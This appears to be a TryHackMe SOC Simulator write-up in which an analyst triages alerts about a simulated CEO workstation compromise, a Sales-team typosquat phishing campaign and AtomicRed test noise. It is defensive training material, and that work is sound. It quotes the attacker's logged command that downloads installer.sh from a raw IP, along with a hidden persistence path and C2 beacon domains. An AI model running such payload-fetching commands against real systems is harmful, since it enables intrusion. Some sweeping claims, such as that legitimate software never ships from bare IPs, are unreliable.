---
tags:
  - CTF
  - TryHackMe
  - writeup
  - blue-team
  - SOC
  - incident-response
  - c2-beaconing
  - linux-compromise
  - privilege-escalation
  - persistence
  - phishing
  - atomicred
  - dga
  - vnc
  - mitre-t1105
  - mitre-t1059
  - mitre-t1548
  - mitre-t1071
  - mitre-t1568
  - mitre-t1566
difficulty: Medium
platform: TryHackMe
date: 2026-05-19
status: Complete
score: 368/400
classification: 135/150 (1 TP misclassified)
---

# SOC Simulator — Red Alert: Command and Control V2

## Summary

A two-thread attack was monitored across 20 alerts against TryHatMe's Linux environment. Thread 1: CEO Michael Ascot's workstation (`Lin-001`) was compromised via VNC (flagged in prior shift handover), with the attacker downloading and executing `installer.sh` from a raw IP C2 server, escalating to root, establishing a hidden persistence backdoor at `/home/michael.ascot/.local/update`, and beaconing to the DGA-based C2 domain `tyhatme.xyz` with rotating subdomains. Thread 2: A coordinated phishing campaign targeting the Sales team hit 5 employees across 3 typosquat domains — all blocked by the firewall. IT Admin Yani Zubair generated significant FP noise via AtomicRed attack simulation activity, all correctly identified as FPs. One TP was misclassified (alert 1011 — Yani's `zo0m.us` connection called FP despite confirmed malicious IP).

**Score: 368/400 | Classification: 135/150 | Escalation: 150/150 (perfect) | Report: 83/100**

---

## Company Directory & Assets

| Name | Role | Host | IP |
|---|---|---|---|
| Michael Ascot | CEO | Lin-001 | 192.168.0.10 |
| Sophie J | HR | Lin-002 | 192.168.0.11 |
| Michelle Smith | Legal | Lin-003 | 192.168.0.12 |
| Roger Fedora | Marketing | Lin-004 | 192.168.0.13 |
| **Yani Zubair** | **IT** | **Lin-005** | **192.168.0.14** |
| Miguel O'Donnell | Sales | Lin-006 | 192.168.0.15 |
| Cain Omoore | Sales | Lin-007 | 192.168.0.16 |
| Kyra Flores | Sales | Lin-008 | 192.168.0.17 |
| Amna Espinoza | Sales | Lin-009 | 192.168.0.18 |
| Ashwin Johnston | Sales | Lin-010 | 192.168.0.19 |
| Safa Prince | Sales | Lin-011 | 192.168.0.20 |
| Diego Summers | Sales | Lin-012 | 192.168.0.21 |
| Armaan Terry | Sales | Lin-013 | 192.168.0.22 |

**Network:** Office `192.168.0.0/24` | DNS ISP: `195.130.130.1` | Public: `154.68.169.178`

**Key handover flags:**
- **Lin-001 (CEO)** — anomalous VNC login detected last shift — monitor closely
- **Yani Zubair** — whitelisted: `exploit-db.com`, `shodan.io`, `abuseipdb.com`
- **Yani Zubair** — running AtomicRed attack simulation framework — expect FP alerts

---

## Alert Summary

| Alert | Type | Classification | Escalate | Notes |
|---|---|---|---|---|
| 1000 | wget atomic-red-team — Yani | FP | No | AtomicRed setup per handover |
| 1001 | chmod install-atomicredteam.ps1 — Yani | FP | No | AtomicRed setup continuation |
| 1002 | abuseipdb.com blocked — Yani | FP | No | Explicitly whitelisted |
| 1003 | ps -a — Yani | FP | No | AtomicRed T1057 simulation |
| 1004 | hatsh0p.com — Ashwin Johnston | TP | No | Phishing blocked, no impact |
| 1005 | nano /etc/hosts — Yani | FP | No | AtomicRed T1565.001 simulation |
| 1006 | slak.com — Diego Summers | TP | No | Phishing blocked, no impact |
| 1007 | wget installer.sh — Lin-001 | TP | Yes | CEO compromise — C2 download |
| 1008 | chmod +x installer.sh — Lin-001 | TP | Yes | Pre-execution preparation |
| 1009 | chmod +x .local/update — root | TP | Yes | Root escalation + persistence |
| 1010 | DNS a1b2c3.tyhatme.xyz — Lin-001 | TP | Yes | C2 beacon — first |
| 1011 | zo0m.us — Yani | **FP (WRONG → should be TP)** | — | Confirmed malicious IP — miscall |
| 1012 | hatsh0p.com — Cain Omoore | TP | No | Phishing blocked, no impact |
| 1013 | DNS wer484.tyhatme.xyz — Lin-001 | TP | Yes | C2 beacon — second (~12min) |
| 1014 | shodan.io blocked — Yani | FP | No | Explicitly whitelisted |
| 1015 | exploit-db.com blocked — Yani | FP | No | Explicitly whitelisted |
| 1016 | apt-get update — Yani | FP | No | Routine admin task |
| 1017 | apt-get upgrade — Yani | FP | No | Routine admin task |
| 1018 | slak.com — Miguel O'Donnell | TP | No | Phishing blocked, no impact |
| 1019 | zo0m.us — Amna Espinoza | TP | No | Phishing blocked, no impact |

---

## Attack Chain 1: Lin-001 CEO Compromise

```
[Prior shift]  Anomalous VNC login on Lin-001 (michael.ascot) — handover flagged
               VNC = attacker's initial access vector
               ↓
05:39:33  1007  wget https://159.65.241.15/installer.sh
               User: michael.ascot (attacker-controlled)
               Directory: /tmp (world-writable staging location)
               Raw IP URL — bypasses DNS, evades domain-based detection
               ↓
05:40:13  1008  chmod +x installer.sh
               Same bash session (parent PID 3481)
               Directory: /tmp
               40 seconds after download — execution imminent
               ↓
05:40:37  1009  chmod +x /home/michael.ascot/.local/update
               User: root (LogonId: 0) ← PRIVILEGE ESCALATION
               New parent bash PID 3485 ← root shell spawned by installer.sh
               Hidden persistence: dotfile directory (.local), disguised as "update"
               ↓
05:40:39  1010  DNS: a1b2c3.tyhatme.xyz → 8.8.8.8
               Source: 192.168.0.10 (Lin-001)
               2 seconds after persistence established
               Subdomain a1b2c3 = DGA/victim identifier
               ↓
05:52:36  1013  DNS: wer484.tyhatme.xyz → 8.8.8.8
               Same source: 192.168.0.10
               ~12 minute interval — regular automated beaconing confirmed
               Rotating subdomains = DGA evasion
```

### Technical Analysis

**Alert 1007 — Initial Access**
- **User:** `michael.ascot` — CEO, under attacker control via VNC
- **Command:** `wget https://159.65.241.15/installer.sh`
- **C2 IP:** `159.65.241.15` — raw IP bypasses DNS-based detection
- **Staging:** `/tmp` — world-writable, no authentication required
- **Red flags:** CEO running `wget` from `/tmp`, raw IP URL, shell script payload
- MITRE: T1105 (Ingress Tool Transfer)

**Alert 1009 — Root Escalation + Persistence**
- **User transition:** `michael.ascot` → `root` (LogonId: 0)
- **Persistence file:** `/home/michael.ascot/.local/update`
- **Evasion:** `.local` dotfile directory (hidden from `ls` without `-a`), filename `update` mimics system process
- **New shell:** Parent PID 3485 (new root bash) vs 3481 (original michael.ascot bash) — confirms root shell spawned
- MITRE: T1548 (Elevation), T1564.001 (Hidden Files)

**Alerts 1010 / 1013 — C2 Beaconing**
- **C2 domain:** `tyhatme.xyz` — typosquat of `tryhatme.com` (missing `r`)
- **Subdomains:** `a1b2c3` → `wer484` — rotating DGA pattern
- **DNS resolver:** `8.8.8.8` (Google DNS) — bypasses corporate DNS monitoring
- **Interval:** ~12 minutes between beacons — automated, consistent
- MITRE: T1071.004 (DNS), T1568.002 (DGA)

---

## Attack Chain 2: Sales Team Phishing Campaign

Five Sales employees targeted across three typosquat domains within ~43 minutes. All connections blocked by firewall — no impact.

| Time | Alert | Employee | Domain | IP | Status |
|---|---|---|---|---|---|
| 05:27:46 | 1004 | Ashwin Johnston (Lin-010) | `hatsh0p.com` | `202.88.154.245` | Blocked |
| 05:36:28 | 1006 | Diego Summers (Lin-012) | `slak.com` | `193.117.166.24` | Blocked |
| 05:46:04 | 1012 | Cain Omoore (Lin-007) | `hatsh0p.com` | `202.88.154.245` | Blocked |
| 06:09:51 | 1018 | Miguel O'Donnell (Lin-006) | `slak.com` | `193.117.166.24` | Blocked |
| 06:11:15 | 1019 | Amna Espinoza (Lin-009) | `zo0m.us` | `185.29.114.159` | Blocked |

**Domain analysis:**
- `hatsh0p.com` — TryHatMe typosquat (0 for o) — 2 hits
- `slak.com` — Slack typosquat — 2 hits
- `zo0m.us` — Zoom typosquat — 1 hit (Sales), 1 hit (Yani/AtomicRed — miscalled FP)

All three domains confirmed malicious via TryDetectThis. Pattern: coordinated phishing campaign targeting Sales department via hat/work tool themed lures. All HTTP (port 80), unencrypted.

---

## Yani Zubair AtomicRed FP Activity

All Yani activity on `Lin-005` originated from bash session parent PID 2999 — same interactive session throughout.

| Alert | Command | AtomicRed Technique | Disposition |
|---|---|---|---|
| 1000 | `wget https://github.com/redcanaryco/atomic-red-team.git` | Framework setup | FP |
| 1001 | `chmod +x install-atomicredteam.ps1` | Framework setup | FP |
| 1002 | Access `abuseipdb.com` | Whitelisted | FP |
| 1003 | `ps -a` | T1057 Process Discovery | FP |
| 1005 | `nano /etc/hosts` | T1565.001 Host File Modification | FP |
| 1011 | Access `zo0m.us` | Phishing simulation — **WRONG: TP** | Miscalled |
| 1014 | Access `shodan.io` | Whitelisted | FP |
| 1015 | Access `exploit-db.com` | Whitelisted | FP |
| 1016 | `apt-get update` | Routine admin | FP |
| 1017 | `apt-get upgrade` | Routine admin | FP |

---

## Miscall Analysis — Alert 1011

**What we called:** FP (AtomicRed simulation)
**What it should be:** TP (confirmed malicious IP)

`zo0m.us` (`185.29.114.159`) was accessed from `192.168.0.14` (Yani Zubair, Lin-005). TryDetectThis confirmed `185.29.114.159` as **malicious**.

**The mistake:** AtomicRed context was used to override confirmed malicious IP reputation. This was wrong.

**Correct reasoning:** AtomicRed simulates attack techniques but does NOT establish actual connections to confirmed malicious infrastructure. A connection to a verified malicious IP is a TP regardless of who initiated it. The correct classification: TP (confirmed malicious destination) with a note that this may be AtomicRed simulation, but the firewall block and malicious IP confirmation override the FP presumption.

**Rule to remember:** Confirmed malicious IP from TryDetectThis = TP. AtomicRed context reduces suspicion but does not override threat intelligence.

---

## IOC Master List

| Indicator | Type | Notes |
|---|---|---|
| `159.65.241.15` | C2 IP | installer.sh delivery server |
| `https://159.65.241.15/installer.sh` | URL | Malware download — raw IP |
| `installer.sh` | Filename | Shell script — root exploit + backdoor |
| `/tmp/installer.sh` | File path | Staging location |
| `/home/michael.ascot/.local/update` | File path | Hidden persistence backdoor |
| `tyhatme.xyz` | C2 Domain | Typosquat of tryhatme.com |
| `a1b2c3.tyhatme.xyz` | C2 subdomain | First beacon — DGA |
| `wer484.tyhatme.xyz` | C2 subdomain | Second beacon — DGA rotating |
| `192.168.0.10` | Host IP | Lin-001 — CEO workstation compromised |
| `michael.ascot` | Username | CEO — attacker-controlled |
| `root` | Privilege | Escalated from michael.ascot |
| `202.88.154.245` | Phishing IP | hatsh0p.com — confirmed malicious |
| `hatsh0p.com` | Phishing domain | TryHatMe typosquat |
| `193.117.166.24` | Phishing IP | slak.com — confirmed malicious |
| `slak.com` | Phishing domain | Slack typosquat |
| `185.29.114.159` | Phishing IP | zo0m.us — confirmed malicious |
| `zo0m.us` | Phishing domain | Zoom typosquat |

---

## Calibration Notes (Score: 368/400)

**1 TP misclassified (alert 1011):**
- `zo0m.us` from Yani's host called FP — should be TP
- **Rule:** Confirmed malicious IP from TryDetectThis = TP regardless of AtomicRed context
- AtomicRed simulates techniques against safe/controlled targets, not actual malicious infrastructure

**Perfect escalation (150/150):**
- All escalation decisions correct — Lin-001 chain escalated throughout, phishing blocked = no escalation

**Report (83/100) — improvement areas:**
- Highlight suspicious nature of non-IT users executing unusual commands more explicitly (CEO running wget from /tmp)
- Include more detail on usernames tied to compromised systems
- Emphasize unusual user behavior patterns in classification reasoning

---

## Key Concepts

**Raw IP URL as C2 indicator**
`https://159.65.241.15/installer.sh` bypasses DNS-based detection entirely — no domain name to block, no DNS query to log. Legitimate software is never distributed via bare IP addresses. Any `wget` or `curl` command using a raw IP URL for a shell script or executable is a high-confidence malicious indicator, especially combined with `/tmp` as the destination.

**DGA rotating subdomains for C2 persistence**
`a1b2c3.tyhatme.xyz` → `wer484.tyhatme.xyz` at 12-minute intervals demonstrates Domain Generation Algorithm behavior. Each beacon uses a different subdomain, making static domain blocking ineffective. Defenders must block the parent domain (`tyhatme.xyz`) and all subdomains (`*.tyhatme.xyz`) rather than individual subdomain entries. The typosquat (`tyhatme` vs `tryhatme`) adds another evasion layer — casual inspection might miss the missing `r`.

**Hidden persistence in dotfile directories**
`/home/michael.ascot/.local/update` uses two evasion techniques: (1) the `.local` directory is hidden from standard `ls` (requires `ls -a`), and (2) the filename `update` mimics legitimate system update processes. Detection: audit `~/.local/`, `~/.config/`, `~/.cache/` for executables; hunt for files with MITRE T1564.001 (Hidden Files) indicators; baseline legitimate dotfile directories.

**AtomicRed context does not override threat intelligence**
When TryDetectThis (or any threat intel platform) confirms an IP as malicious, that classification stands regardless of who initiated the connection. AtomicRed simulates attack techniques but uses controlled, safe infrastructure — it does not connect to actual known-malicious IPs. If an AtomicRed session generates a confirmed malicious IP connection, either: (a) AtomicRed was misconfigured and connected to real infrastructure, or (b) it's a genuine attack coinciding with the simulation. Either way: TP.

**Coordinated Sales phishing campaigns**
Five employees across a ~43-minute window across three different typosquat domains indicates a coordinated campaign with multiple phishing email templates. Key indicators: multiple employees from the same department, similar timing, all HTTP (not HTTPS), all typosquats of commonly-used tools (Slack, Zoom) or company-specific domains (hatsh0p). Response: send department-wide phishing awareness alert immediately; hunt for the delivery emails across all employee inboxes.

---

## Lessons Learned

1. **Confirmed malicious IP trumps AtomicRed context.** TryDetectThis confirmation = TP. Always check IPs against threat intelligence before applying FP context, even for known-safe users running simulation frameworks.

2. **CEO running `wget` from `/tmp` with a raw IP URL is always a critical alert.** Non-technical executive users don't manually execute `wget` commands. The combination of unusual user + unusual tool + raw IP + `/tmp` staging is a four-factor critical indicator. Flag the user behavior explicitly in reports.

3. **VNC on Linux workstations is a high-value attack surface.** The attacker's initial access came via VNC on the CEO's machine (flagged in prior shift). VNC should require VPN + MFA, be restricted to management IPs only, or be disabled on executive workstations entirely.

4. **Firewall whitelist requests must be implemented promptly.** Yani's three whitelisted sites generated FP alerts throughout the shift because the firewall rule wasn't updated after the approved whitelist request. Delayed rule updates create unnecessary analyst burden.

5. **Hunt for parent domain when rotating subdomains are detected.** When two beacons to `a1b2c3.tyhatme.xyz` and `wer484.tyhatme.xyz` appear, block `*.tyhatme.xyz` immediately — don't wait for the third subdomain to confirm the pattern. One DGA beacon + one subdomain rotation = confirmed C2 infrastructure.

---

*TryHackMe SOC Simulator — Red Alert: Command and Control V2 | Score: 368/400 ✅*
